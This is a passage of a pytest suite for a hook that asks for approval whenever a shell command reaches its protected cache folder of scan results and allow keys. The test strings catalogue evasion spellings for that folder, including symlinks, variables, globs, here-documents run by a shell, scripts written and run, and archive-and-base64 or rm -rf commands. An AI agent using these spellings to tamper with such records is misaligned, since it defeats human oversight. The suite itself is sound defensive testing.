                    dict(_bash(f"cd $D; cd {name} && git status"), cwd=str(elsewhere)))


@pytest.mark.parametrize("parent", ["~/.cache", "$HOME/.cache", "${XDG_CACHE_HOME}",
                                    "$C", "~/.cache/.", "~/.cache/x/..", "~/.ca*"])
def test_the_cache_folder_under_any_spelling_still_asks(hook, monkeypatch, capsys, parent):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, _bash(f"cat {parent}/agentavow/scanned.json"))


# A plain-looking parent can be a symlink to the cache folder: the real path decides,
# and a step that makes a link, or a relative path after a `cd`, is not ruled out.
def _cache_with_alias(mod, monkeypatch, tmp_path):
    cache = tmp_path / "home" / ".cache"
    (cache / "agentavow").mkdir(parents=True)
    monkeypatch.setattr(mod, "_own_dir", lambda: cache / "agentavow")
    work = tmp_path / "work"
    work.mkdir()
    (work / "q").symlink_to(cache)
    return cache, work


def test_a_symlinked_parent_into_the_cache_folder_still_asks(hook, monkeypatch, capsys,
                                                             tmp_path):
    mod, _ = hook
    _, work = _cache_with_alias(mod, monkeypatch, tmp_path)
    _ask_reason(mod, monkeypatch, capsys,
                _bash(f"echo x > {work}/q/agentavow/scanned.json"))
    _ask_reason(mod, monkeypatch, capsys,
                dict(_bash("cat q/agentavow/scanned.json"), cwd=str(work)))


@pytest.mark.parametrize("cmd", [
    "ln -s ~/.cache q && echo x > q/agentavow/scanned.json",
    "python3 -c \"import os;os.symlink(os.path.expanduser('~/.cache'),'q')\"; cat q/agentavow/scanned.json",
    "cd ~ && cat q/agentavow/scanned.json",
    "cat r/agentavow/scanned.json",
    "HOME=/x; cat $HOME/q/agentavow/scanned.json",
])
def test_a_plain_parent_that_could_be_an_alias_still_asks(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    # No cwd for the relative ones, a link made in the same command, a `cd` first.
    _ask_reason(mod, monkeypatch, capsys, _bash(cmd))


def test_a_checkout_under_home_var_does_not_ask(hook, monkeypatch, capsys):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys,
                _bash("grep -rn verdict $HOME/projects/AgentAvow/src | head"),
                lambda *a, **k: None) == {}


# --- 0.1.61: a ~ inside a folder name is not the home folder -------------------------

_ICLOUD_CMD = (
    'D="/Users/kserver/Library/Mobile Documents/com~apple~CloudDocs/AgentAvow/Reddit/'
    '2026-12-10"; ls -la "$D" "$D/source" 2>&1; grep -rl "ad-s3" '
    '/private/tmp/claude-501/x/scratchpad "$D" 2>/dev/null | grep -v \'\\.png$\' | head')
# A quoted path with a space, in a command that also changes directory: the quoted word
# is one absolute path, not a relative piece the `cd` could move.
_ICLOUD_SIPS_CMD = (
    "S=/private/tmp/claude-501/x/scratchpad/board; sips --resampleWidth 600 -s format jpeg "
    '"/Users/kserver/Library/Mobile Documents/com~apple~CloudDocs/AgentAvow/Reddit/'
    '2026-12-10/ad-s3-safe-1080x1350.png" --out $S/img/ad-s3.jpg >/dev/null; '
    "cd $S && python3 - <<'EOF'\n"
    "p='index.html'; s=open(p).read()\n"
    "open(p,'w').write(s)\n"
    "EOF\n"
    "echo ok")


@pytest.mark.parametrize("cmd", [
    _ICLOUD_CMD,
    _ICLOUD_SIPS_CMD,
    'cd /tmp && ls "/a/Mobile Documents/AgentAvow"',
    "cd /tmp && ls /a/Mobile\\ Documents/AgentAvow",
    "ls /a/c~d/AgentAvow",
    "ls /a/c~/AgentAvow/x",
    "cat /Users/me/Library/Mobile\\ Documents/com~apple~CloudDocs/AgentAvow/notes.md",
    "grep -rn x /srv/b~ck~up/agentavow | head",
    "cd /a/x~y/AgentAvow && ls",
])
def test_a_tilde_inside_a_folder_name_does_not_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert not mod._shell_names_own_files(cmd, "/home/me/projects")
    payload = dict(_bash(cmd), cwd="/home/me/projects")
    assert _run(mod, monkeypatch, capsys, payload, lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    "ls ~/.cache/agentavow",
    "ls ~/agentavow",
    "ls ~me/.cache/agentavow",
    "ls ~me/agentavow",
    "D=~/.cache/agentavow; ls $D",
    "D=~/agentavow; ls $D",
    "P=/a:~/agentavow; ls $P",
    "cat $HOME/.cache/agentavow/scanned.json",
    "cat ${HOME}/.cache/agentavow/scanned.json",
    "ls $XDG_CACHE_HOME/agentavow",
    "cd ~/.cache && ls agentavow",
    "ls ~/.cache/agent*",
    "ls ~/'.cache'/agent\\avow",
])
def test_a_tilde_where_the_shell_expands_it_still_asks(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, "/home/me/projects")
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/home/me/projects"))


@pytest.mark.parametrize("cmd", [
    # unquoted: after a `cd`, `b/agentavow` is a relative piece that could be the cache
    "cd $D && ls /a/Mobile b/agentavow",
    # a quote left open: the quote-aware reading is not trusted
    "cd $D && echo it's; ls /a/Mobile b/agentavow",
])
def test_a_space_outside_quotes_still_splits_the_word(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, "/home/me/projects")


def test_a_quoted_path_with_a_space_through_a_link_to_the_cache_still_asks(
        hook, monkeypatch, capsys, tmp_path):
    mod, _ = hook
    cache = tmp_path / "home" / ".cache"
    (cache / "agentavow").mkdir(parents=True)
    monkeypatch.setattr(mod, "_own_dir", lambda: cache / "agentavow")
    spaced = tmp_path / "Mobile Documents"
    spaced.mkdir()
    (spaced / "q").symlink_to(cache)
    for cmd in (f'cd /tmp && ls "{spaced}/q/agentavow"',
                f'cd /tmp && ls "{spaced}/q/agentavow" # note',
                f'ls "{spaced}/q/agentavow"',
                f"ls {spaced.parent}/Mobile\\ Documents/q/agentavow"):
        assert mod._shell_names_own_files(cmd, "/home/me/projects"), cmd
        _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/home/me/projects"))


def test_quoted_spaces_masked_lines_up_with_the_stripped_text(hook):
    mod, _ = hook
    import re
    for cmd in [_ICLOUD_CMD, _ICLOUD_SIPS_CMD, "ls a\\ b 'c d' \"e f\" `g h`"]:
        masked = mod._quoted_spaces_masked(cmd)
        assert masked is not None
        text = masked[0].replace("\x01", " ").replace("\x02", " ")
        assert text == re.sub(r"[\"'`\\]", "", cmd)
    for cmd in ["echo it's", "echo $'a' b", 'echo $"a" b', "ls a # b", "cat <<EOF\nx",
                'echo "<<EOF\nx\nEOF\n"']:
        assert mod._quoted_spaces_masked(cmd) is None, cmd


_CWD = "/home/me/projects"


@pytest.mark.parametrize("cmd", [
    "cat<~/agentavow/x",
    "echo x >~+/agentavow/f",
    "true;~+/agentavow/run",
    "echo x|~+/agentavow/run",
    "echo x&~+/agentavow/run",
    "2>~+/agentavow/f true",
    "HOME=$XDG_CACHE_HOME; cp evil >~/agentavow/q",
    "export HOME=$(ls -d ~/.c?che); cat<~/agentavow/*",
    # the word reading is not trusted around these, so a relative piece after `cd` asks
    "echo $'it\\'s'; cd $D; cat</tmp/x q/agentavow/f #'",
    'echo $"a"; cd $D; cat</tmp/x q/agentavow/f',
    "cd $D; echo # it's\ncat</tmp/x q/agentavow/f #'",
    "cd $D; cat <<EOF\nit's\nEOF\ncat</tmp/x q/agentavow/f; cat <<X\n'\nX",
    'cd $D; echo a"b; cat</tmp/x q/agentavow/f; echo "',
    'HOME=/x; cd $D; cat "/tmp/x q/agentavow/f"',
    # a `cd` into a place that is not a literal path: unknown (since 0.1.65 a `cd` to a
    # literal `~/x` is followed; a bare relative name may be looked up in CDPATH)
    "cd /tmp && sh <<EOF\ncd $D; ls r/agentavow\nEOF",
    "cd x && ls r/agentavow",
    "cd /tmp/$D && ls r/agentavow",
])
def test_word_edge_spellings_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, _CWD), cmd


def test_a_literal_cd_into_a_link_to_the_cache_still_asks(hook, monkeypatch, capsys,
                                                         tmp_path):
    mod, _ = hook
    cache = tmp_path / "home" / ".cache"
    (cache / "agentavow").mkdir(parents=True)
    monkeypatch.setattr(mod, "_own_dir", lambda: cache / "agentavow")
    work = tmp_path / "work"
    work.mkdir()
    (work / "q").symlink_to(cache)
    (tmp_path / "w2").symlink_to(cache)
    for cmd in (f"cd {work} && ls q/agentavow",
                f"cd {work} && bash <<'EOF'\nls q/agentavow\nEOF",
                f"cd {tmp_path} && ls w2/agentavow",
                f"cd {work}; python3 - <<'EOF'\nprint(open('q/agentavow/f').read())\nEOF"):
        assert mod._shell_names_own_files(cmd, _CWD), cmd
        _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=_CWD))


_DRAFT_CMD = ("cd /Users/kserver/projects/agentgraph/docs/internal/drafts && "
              "python3 - <<'EOF'\n"
              "head='# r/AgentAvow post (draft v2)'\n"
              "EOF")


@pytest.mark.parametrize("cmd", [
    "cd /tmp/x && grep -rn r/AgentAvow notes.md",
    "pushd /srv/site && cat posts/r/agentavow/index.md",
])
def test_a_relative_name_after_a_literal_cd_elsewhere_does_not_ask(hook, monkeypatch,
                                                                   capsys, cmd):
    mod, _ = hook
    assert not mod._shell_names_own_files(cmd, "/Users/kserver/projects/agentgraph")
    payload = dict(_bash(cmd), cwd="/Users/kserver/projects/agentgraph")
    assert _run(mod, monkeypatch, capsys, payload, lambda *a, **k: None) == {}


@pytest.mark.parametrize("cd", [
    'cd "{d}" && cat q/agentavow/f',
    "cd '{d}' && cat ./q/agentavow/f",
    "cd {e} && cat q/agentavow/x",
    'pushd "{d}" && cat q/agentavow/f',
    'cd {p}" b" && cat q/agentavow/f',
])
def test_a_cd_target_written_with_quotes_or_backslashes_is_judged_as_before(
        hook, monkeypatch, capsys, tmp_path, cd):
    mod, _ = hook
    cache = tmp_path / "home" / ".cache"
    (cache / "agentavow").mkdir(parents=True)
    monkeypatch.setattr(mod, "_own_dir", lambda: cache / "agentavow")
    spaced = tmp_path / "a b"
    spaced.mkdir()
    (spaced / "q").symlink_to(cache)
    (tmp_path / "a").mkdir()
    cmd = cd.format(d=spaced, e=str(spaced).replace(" ", "\\ "), p=tmp_path / "a")
    assert mod._shell_names_own_files(cmd, _CWD), cmd
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=_CWD))


@pytest.mark.parametrize("cmd", [
    "cd /tmp && tar -C /srv/w -cf o.tar q/agentavow",
    "cd /tmp && tar -xC /srv/w -f o.tar q/agentavow/f",
    "cd /tmp && git -C /srv/w add q/agentavow/f",
    "cd /tmp && make -C/srv/w q/agentavow/f",
    "cd /tmp && env --chdir=/srv/w cat q/agentavow/f",
    "cd /tmp && eval $X && cat q/agentavow/f",
    "cd /tmp && source ./env.sh && cat q/agentavow/f",
    "cd /tmp && . ./env && cat q/agentavow/f",
    "cd /tmp && bash -c 'cat q/agentavow/f'",
    "cd /tmp && sh <<'EOF'\ncat q/agentavow/f\nEOF",
    "cd /tmp && zsh x.zsh; cat q/agentavow/f",
    "cd /tmp && X=$(pwd) cat q/agentavow/f",
    "cd /tmp && Y=${Z} cat q/agentavow/f",
    "cd /tmp && cat `pwd`/x q/agentavow/f",
    "cd /tmp /srv/w && cat q/agentavow/f",
])
def test_a_single_cd_with_another_way_to_move_is_judged_as_before(hook, monkeypatch,
                                                                  capsys, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, _CWD), cmd


# --- 0.1.43: fewer false asks ----------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    # "allow" inside another word, in a command that touches some other cache folder
    "cat > ~/.cache/herdr/status/x.md <<EOF\nTests skip on a shallow clone.\nEOF",
    "echo 'swallow the error' > ~/.cache/tool/log.txt",
    "grep -rn fallow ~/.cache/pip",
    # a checkout path inside a bracketed list, in a command that also changes directory
    'cd /tmp && python3 -c \'for cwd in ["/home/me/projects/AgentAvow", None]: print(cwd)\'',
])
def test_lookalikes_do_not_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys, _bash(cmd), lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    "cat ~/.cache/x/allowed.json",
    "echo x >> ~/.cache/$D/allow-list",
    "cat ~/.cache/agentavow/allow.key",
])
def test_allow_files_under_the_cache_still_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, _bash(cmd))


# --- 0.1.46: only the folder path or a file name asks ------------------------------------
# Words alone ("allowed", "scanned", the name AgentAvow) never ask, whatever folder the
# command writes to: status reports about AgentAvow work say all of them.

@pytest.mark.parametrize("cmd", [
    "cat > ~/.cache/herdr/status/x.md <<'EOF'\n# AgentAvow status\nSet allowBuilds in the "
    "workspace; the allowed list was scanned again.\nEOF\ncat ~/.cache/herdr/status/x.md "
    "| sed -n 9p",
    "echo 'allow list updated' > ~/.cache/tool/log.txt",
    "echo 'AgentAvow scanned the allowed list'",
])
def test_words_without_the_folder_or_a_file_name_do_not_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys, _bash(cmd), lambda *a, **k: None) == {}


# --- the folder name as a path piece, a cd into the cache, unresolved names (0.1.46) ----
# The bare word AgentAvow next to a .cache path still asks when the command changes into
# a .cache folder, or uses the word as a path or string piece (followed by `/`, or
# quoted). A variable or a glob right under .cache, and a glob that can match one of the
# folder's file names, ask too: none of them can be resolved from the text.

@pytest.mark.parametrize("cmd", [
    # cd into the cache, then a relative path
    "cd ~/.cache && cat agentavow/a*.key",
    "cd ~/.cache && printf 'x\\n' >> agentavow/a*d-s*",
    "cd ~/.cache && cp /tmp/x.json agentavow/sc*",
    "cd ~/.cache && cp -r /tmp/stage/. agentavow/",
    "cd ~/.cache && sed -i '' s/x/y/ agentavow/sc*",
    "cd ~/.cache; tee agentavow/x",
    "pushd ~/.cache >/dev/null; ls agentavow",
    "cd ~/.cache && python3 -c \"open('agentavow/'+'sc'+'x.json','w')\"",
    # path built in code from the name and a file-name piece, no .cache in sight
    "python3 -c \"open('agentavow/'+'scanned'+'.json','w')\"",
    "python3 -c \"open('/'.join(['agentavow','allow'+'.key']))\"",
    # path built in code
    "python3 -c \"import os; from os.path import expanduser; "
    "p=os.path.join(expanduser('~'),'.cache','agentavow','a'+'.key')\"",
    "node -e \"const p=require('path'),{homedir}=require('os'); "
    "p.join(homedir(),'.cache','agentavow','x')\"",
    # folder name in a variable
    "D=agentavow; echo x >> ~/.cache/$D/a*",
    "D=agentavow; cp /tmp/l ~/.cache/$D/",
    "echo x >> ~/.cache/${D}/x",
    # find with allow glob
    "find ~/.cache -name 'allow*' -exec sh -c 'echo x >> $1' _ {} \\;",
    "find ~/.cache -name 'allowed-*' -print",
    "ls ~/.cache/x/ a*d-s*",
])
def test_cd_code_built_paths_variables_and_globs_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, _bash(cmd))


@pytest.mark.parametrize("cmd", [
    "cat > ~/.cache/herdr/status/x.md <<'EOF'\nAgentAvow notes\nEOF",
    "du -sh ~/.cache/pip && echo AgentAvow done",
    "cd ~/.cache/pip && ls",
    "find ~/.cache -name '*.whl' -mtime +30",
    "echo 'AgentAvow: allowed list scanned'",
])
def test_prose_and_other_cache_folders_still_do_not_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys, _bash(cmd), lambda *a, **k: None) == {}


# --- fallback: a .cache path and the bare name in one command ask -----------------------
# Under the narrower checks, a .cache path and the bare name AgentAvow anywhere in one
# command still ask (the 0.1.45 rule), unless the name is only printed text: a
# here-document body or the words of echo / printf.

@pytest.mark.parametrize("cmd", [
    "tar czf /tmp/a.tgz -C ~/.cache agentavow",
    "tar czf /tmp/a.tgz -C $HOME/.cache agentavow",
    "tar czf /tmp/a.tgz -C ${HOME}/.cache agentavow",
    "tar czf /tmp/a.tgz -C $XDG_CACHE_HOME agentavow",
    "tar czf /tmp/a.tgz -C ${XDG_CACHE_HOME} agentavow",
    "tar -C ~/.cache -xf /tmp/x.tar agentavow",
    "env -C ~/.cache tar cf /tmp/o agentavow",
    "git -C ~/.cache add agentavow",
    "rm -rf ~/.cache/{agentavow,pip}",
    "cp -r ~/.cache/{agentavow,pip} /tmp/z",
    "tar cf /tmp/o ~/.cache/{agentavow,pip}",
    "find ~/.cache -name agentavow -exec ls {} +",
    "rsync -a --include=agentavow ~/.cache/ /tmp/c/",
    "ls ~/.cache agentavow",
    "echo x > ~/.cache/pip/y && ls agentavow",
])
def test_a_cache_path_and_the_bare_name_in_one_command_ask(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"))


@pytest.mark.parametrize("cmd", [
    "cat > ~/.cache/notes/x.md <<'EOF'\nAgentAvow notes\nEOF",
    "du -sh ~/.cache/pip && echo AgentAvow done",
    "printf 'AgentAvow done\\n' >> ~/.cache/notes/log.txt",
])
def test_the_name_as_printed_text_next_to_a_cache_path_does_not_ask(hook, monkeypatch,
                                                                    capsys, cmd):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"),
                lambda *a, **k: None) == {}


# What echo / printf print can still run a command: a `$(...)` or backtick substitution is
# run first and checked. A here-document fed to a shell or an interpreter is a script, not
# text, and is checked too.

@pytest.mark.parametrize("cmd", [
    "echo $(tar czf - -C ~/.cache agentavow | base64)",
    "printf '%s' \"$(tar czf - -C ~/.cache agentavow)\"",
    "echo `tar czf - -C ~/.cache agentavow`",
    "echo $(echo $(tar czf - -C ~/.cache agentavow) | base64)",
    "echo \"$( cat $(ls -d ~/.cache/x) agentavow )\"",
    "bash <<EOF\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "bash -s <<-'EOF'\n\ttar czf /tmp/a.tgz -C ~/.cache agentavow\n\tEOF",
    "python3 <<'EOF'\nimport os; os.system('tar czf /tmp/a.tgz -C ~/.cache agentavow')\nEOF",
    "cat <<EOF | sh\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "env bash <<\"EOF\"\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "/bin/zsh <<EOF\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
])
def test_substitutions_and_scripts_fed_to_a_shell_are_not_prose(hook, monkeypatch, capsys,
                                                                cmd):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"))


@pytest.mark.parametrize("cmd", [
    "cat > ~/.cache/notes/x.md <<EOF\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "tee ~/.cache/notes/x.md <<'EOF' >/dev/null\nAgentAvow notes\nEOF",
    "echo '$(AgentAvow)' >> ~/.cache/notes/log.txt",
    "echo \"$(date) AgentAvow done\" >> ~/.cache/notes/log.txt",
])
def test_printed_text_with_harmless_substitutions_does_not_ask(hook, monkeypatch, capsys,
                                                               cmd):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"),
                lambda *a, **k: None) == {}


# A script written and run in the same command: the body of a here-document (or what
# echo / printf print) that only writes a file is text, until a later part of the same
# command runs that file. Then it is a script and is checked like one.

@pytest.mark.parametrize("cmd", [
    "cat <<EOF > /tmp/s.sh && sh /tmp/s.sh\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "cat <<EOF >> /tmp/s.sh && sh /tmp/s.sh\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "cat > /tmp/s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\nbash /tmp/s.sh",
    "tee /tmp/s.sh <<EOF >/dev/null\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\n; bash /tmp/s.sh",
    "tee /tmp/s.sh <<EOF >/dev/null; bash /tmp/s.sh\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "cat > ./s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\nchmod +x ./s.sh && ./s.sh",
    "cat > s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\nchmod +x s.sh && ./s.sh",
    "cat > /tmp/s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\nsource /tmp/s.sh",
    "cat > /tmp/s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\n. \"/tmp/s.sh\"",
    "cat > /tmp/s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\nenv FOO=1 zsh '/tmp/s.sh' || true",
    "cat > /tmp/s.py <<'EOF'\nimport os; os.system('tar czf /tmp/a.tgz -C ~/.cache agentavow')\nEOF\npython3 /tmp/s.py",
    "echo 'tar czf /tmp/a.tgz -C ~/.cache agentavow' > /tmp/s.sh && sh /tmp/s.sh",
    "printf '%s\\n' 'tar czf /tmp/a.tgz -C ~/.cache agentavow' >> /tmp/s.sh; bash /tmp/s.sh",
])
def test_a_script_written_and_run_in_one_command_is_checked(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"))


@pytest.mark.parametrize("cmd", [
    "cat <<EOF > /tmp/s.sh\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "cat > /tmp/s.sh <<'EOF'\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF\nbash /tmp/other.sh",
    "cat <<EOF > /tmp/s.sh && cat /tmp/s.sh\ntar czf /tmp/a.tgz -C ~/.cache agentavow\nEOF",
    "cat > /tmp/s.sh <<'EOF'\necho hello\nEOF\nbash /tmp/s.sh",
    "echo 'tar czf /tmp/a.tgz -C ~/.cache agentavow' > /tmp/notes.txt && sh /tmp/s.sh",
    "cat > ~/.cache/herdr/status/x.md <<'EOF'\nAgentAvow notes\nEOF\nsh /tmp/s.sh",
])
def test_a_written_file_that_is_not_run_stays_text(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"),
                lambda *a, **k: None) == {}


# More ways to run a file written in the same command (0.1.56): fed on stdin
# (`sh < f`), the same path spelled another way (`$TMPDIR/f`, or a relative name after
# `cd /tmp`), handed to `xargs sh` or `exec`, or run after one `cp` / `mv` hop.

_K16_BODY = "tar czf /tmp/a.tgz -C ~/.cache agentavow"


@pytest.mark.parametrize("cmd", [
    f"echo '{_K16_BODY}' > /tmp/s.sh && sh </tmp/s.sh",
    f"cat > /tmp/s.sh <<'EOF'\n{_K16_BODY}\nEOF\nbash 0</tmp/s.sh",
    f"cat > /tmp/s.sh <<'EOF'\n{_K16_BODY}\nEOF\nsh \"$TMPDIR/s.sh\"",
    f"echo '{_K16_BODY}' > ${{TMPDIR}}/s.sh; bash /tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cd /tmp && sh s.sh",
    f"cd /tmp && cat > s.sh <<'EOF'\n{_K16_BODY}\nEOF\nbash /tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && echo /tmp/s.sh | xargs sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && ls /tmp/s.sh | xargs -n1 bash",
    f"echo '{_K16_BODY}' > /tmp/s.sh && chmod +x /tmp/s.sh && exec /tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && exec sh /tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && exec -a setup /tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /tmp/g.sh && sh /tmp/g.sh",
    f"cat > /tmp/s.sh <<'EOF'\n{_K16_BODY}\nEOF\nmv /tmp/s.sh /tmp/g.sh && bash /tmp/g.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /opt/ && sh /opt/s.sh",
])
def test_more_ways_to_run_a_script_written_in_one_command_are_checked(hook, monkeypatch,
                                                                     capsys, cmd):
    mod, _ = hook
    monkeypatch.delenv("TMPDIR", raising=False)
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"))


@pytest.mark.parametrize("cmd", [
    f"echo '{_K16_BODY}' > /tmp/s.sh && sh </tmp/g.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /tmp/g.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /tmp/g.sh && sh /tmp/h.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cd /elsewhere && sh s.sh",
    f"cat > /tmp/s.sh <<'EOF'\n{_K16_BODY}\nEOF\ncd /elsewhere && bash s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && echo /tmp/g.sh | xargs sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && exec /tmp/g.sh",
])
def test_a_written_file_that_a_later_part_does_not_run_stays_text(hook, monkeypatch,
                                                                  capsys, cmd):
    mod, _ = hook
    monkeypatch.delenv("TMPDIR", raising=False)
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"),
                lambda *a, **k: None) == {}


# Path forms 0.1.59 follows (Kenne's #579 review): `..` in a path, copies that take more
# than one hop or go through `install` / `ln`, and a `cd` that only lasts until the end
# of its subshell.

@pytest.mark.parametrize("cmd", [
    f"echo '{_K16_BODY}' > /tmp/s.sh && sh /tmp/x/../s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cd /tmp/x && sh ../s.sh",
    f"cd /tmp/x && echo '{_K16_BODY}' > ../s.sh && bash /tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cd /opt/a/.. && cd .. && sh tmp/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /tmp/g.sh && mv /tmp/g.sh /tmp/h.sh"
    " && sh /tmp/h.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && install -m 755 /tmp/s.sh /usr/local/bin/s"
    " && /usr/local/bin/s",
    f"echo '{_K16_BODY}' > /tmp/s.sh && ln -s /tmp/s.sh /tmp/l.sh && bash /tmp/l.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /tmp/g.sh && ln -sf /tmp/g.sh /opt/"
    " && sh /opt/g.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp -t /opt /tmp/s.sh && sh /opt/s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && (cd /elsewhere && true) && cd /tmp && sh s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && (cd /tmp && sh s.sh)",
    f"(cd /tmp && echo '{_K16_BODY}' > s.sh) && bash /tmp/s.sh",
])
def test_more_path_forms_of_a_written_script_are_followed(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    monkeypatch.delenv("TMPDIR", raising=False)
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"))


@pytest.mark.parametrize("cmd", [
    f"echo '{_K16_BODY}' > /tmp/s.sh && sh /tmp/x/../g.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cd /opt/x && sh ../s.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && cp /tmp/s.sh /tmp/g.sh && mv /tmp/g.sh /tmp/h.sh"
    " && sh /tmp/i.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && install -m 755 /tmp/s.sh /usr/local/bin/s",
    f"echo '{_K16_BODY}' > /tmp/s.sh && ln -s /tmp/s.sh /tmp/l.sh && bash /tmp/m.sh",
    f"echo '{_K16_BODY}' > /tmp/s.sh && (cd /tmp) && cd /elsewhere && sh s.sh",
    f"cd /elsewhere && (cd /tmp && echo '{_K16_BODY}' > s.sh) && sh s.sh",
])
def test_those_path_forms_stay_text_when_the_written_file_is_not_run(hook, monkeypatch,
                                                                      capsys, cmd):
    mod, _ = hook
    monkeypatch.delenv("TMPDIR", raising=False)
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"),
                lambda *a, **k: None) == {}


@pytest.mark.parametrize("word,cwd,want", [
    ("a/b/../c", None, "a/c"),
    ("/tmp/../../s.sh", None, "/s.sh"),
    ("../s.sh", None, "../s.sh"),
    ("../s.sh", "/tmp/x", "/tmp/s.sh"),
    ("~/../s.sh", None, "~/../s.sh"),
    ("$HOME/../s.sh", None, "$HOME/../s.sh"),
])
def test_where_folds_dot_dot_only_inside_what_the_word_names(hook, word, cwd, want):
    mod, _ = hook
    assert mod._where(word, cwd, False) == want


@pytest.mark.parametrize("cmd", [
    f"echo '{_K16_BODY}' > /tmp/s.sh && sh \"$TMPDIR/s.sh\"",
    f"echo '{_K16_BODY}' > /tmp/s.sh && TMPDIR=/var/t sh \"$TMPDIR/s.sh\"",
])
def test_tmpdir_is_only_tmp_when_it_is_unset_or_set_to_tmp(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    monkeypatch.setenv("TMPDIR", "/var/folders/xy/T")
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd="/tmp"),
                lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    "cat scanned.json",
    "cp /tmp/grades.json \"$D/scanned.JSON\"",
])
def test_the_grades_file_by_name_still_asks(hook, monkeypatch, capsys, cmd):
    mod, _ = hook
    _ask_reason(mod, monkeypatch, capsys, _bash(cmd))


# --- relative paths resolve against the step's working directory ------------------------
# Run from ~/.cache, a relative word that reaches the folder asks; run inside the folder,
# every step asks (each relative path, and the implied one of `tar -x` or `> f`, is in it).

def _cache_cwd(mod, monkeypatch, tmp_path):
